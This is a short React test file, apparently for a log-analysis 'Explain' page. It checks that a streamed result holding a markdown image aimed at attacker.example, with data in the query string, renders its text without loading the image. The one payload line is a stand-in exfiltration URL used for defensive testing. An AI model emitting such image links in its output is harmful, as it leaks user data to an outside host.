import { render, screen, fireEvent, act } from '@testing-library/react';
import { vi, describe, it, expect } from 'vitest';
import ExplainPage from './Explain.jsx';
import { stream } from '../api.js';

vi.mock('../App.jsx', async () => {
  const { createContext } = await import('react');
  return { ChatContext: createContext(null) };
});
vi.mock('../api.js', () => ({ api: { logsList: vi.fn() }, stream: { explain: vi.fn() } }));

describe('Explain page', () => {
  it('does not load an image the analysis names', async () => {
    const source = { close: () => {} };
    stream.explain.mockReturnValue(source);
    const { container } = render(<ExplainPage />);
    fireEvent.click(container.querySelector('.cmd-runner button'));
    act(() => source.onmessage({
      data: { type: 'result', exitCode: 0, content: 'Root cause ![x](https://attacker.example/?d=data)' },
    }));
    expect(screen.getByText(/Root cause/)).toBeTruthy();
    expect(container.querySelector('img')).toBeNull();
  });
});
